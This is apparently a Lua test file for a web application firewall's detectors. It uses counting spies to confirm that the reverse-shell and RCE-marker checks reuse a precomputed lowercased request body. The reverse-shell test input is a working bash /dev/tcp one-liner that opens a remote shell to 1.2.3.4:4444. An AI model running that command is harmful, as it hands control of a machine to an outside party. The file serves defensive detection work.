-- Tests for the per-request memoization threaded into the args/body detectors
-- (audit F59; F58's were the query rules', which have no Lua any more).
--
-- F59: detect_reverse_shell + search_rce_markers (persistence/rootkit/lolbin/
--      coinminer) each rebuilt lower(cap(body,max_scan_len)); they now accept a
--      precomputed _bl (the shared get_body_lc() memo).
--
-- The change is behavior-neutral (the memo equals what each detector computes),
-- so a plain behavior test can't distinguish fixed from unfixed. These tests use
-- counting spies to prove the precomputed value is actually USED (helper not
-- recomputed) while the detection result is identical.

package.path = "configs/lua/?.lua;" .. package.path
local det = require("cfm_waf_detectors")

-- The spy normalize/lower are SIMPLIFIED (lowercase only; the real normalize also
-- url-decodes). That is sufficient here: this test proves the precomputed value is
-- USED (0 recompute calls) and that spy-world results match. Real-util byte-parity
-- between the memo and each detector's own computation is covered end-to-end by the
-- WAF severity suite (which drives these detectors through the real cfm_waf.check).
local norm_calls, lower_calls = 0, 0
det.init({ max_scan_len = 2048 }, {
  has      = function(h, n) return h ~= nil and n ~= nil and h:find(n, 1, true) ~= nil end,
  cap      = function(s, n) s = s or ""; if #s > n then return s:sub(1, n) end return s end,
  lower    = function(s) lower_calls = lower_calls + 1; return string.lower(s or "") end,
  normalize = function(s) norm_calls = norm_calls + 1; return string.lower(s or "") end,
  scan_str = function(uri, args) return string.lower((uri or "") .. " " .. (args or "")) end,
})

local fails = 0
local function check(cond, msg)
  if cond then return end
  fails = fails + 1
  io.stderr:write("FAIL: " .. msg .. "\n")
end

-- ── F59a: detect_reverse_shell (inline body-lower) respects _bl ───────────────
local RS_BODY = "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"

lower_calls = 0
check(det.detect_reverse_shell("/x", "", RS_BODY, "scanua") == "BASH_TCP",
      "F59: detect_reverse_shell fallback detects BASH_TCP")
check(lower_calls >= 1, "F59: fallback lowercases the body")

lower_calls = 0
check(det.detect_reverse_shell("/x", "", RS_BODY, "scanua", string.lower(RS_BODY)) == "BASH_TCP",
      "F59: precomputed _bl yields the identical result")
check(lower_calls == 0, "F59: precomputed _bl avoids re-lowering the body (got " .. lower_calls .. ")")

-- ── F59b: search_rce_markers path (via detect_persistence) respects _bl ───────
lower_calls = 0
det.detect_persistence("/x", "", "benign persistence body", "scanua")
check(lower_calls >= 1, "F59: search_rce_markers fallback lowercases the body")

lower_calls = 0
det.detect_persistence("/x", "", "benign persistence body", "scanua", "precomputed-bl")
check(lower_calls == 0, "F59: search_rce_markers respects the precomputed _bl (got " .. lower_calls .. ")")

if fails > 0 then
  io.stderr:write("\n" .. fails .. " test(s) failed in cfm_waf_memo_test.lua\n")
  os.exit(1)
end
io.stdout:write("ok: WAF per-request args/body memoization (F59)\n")
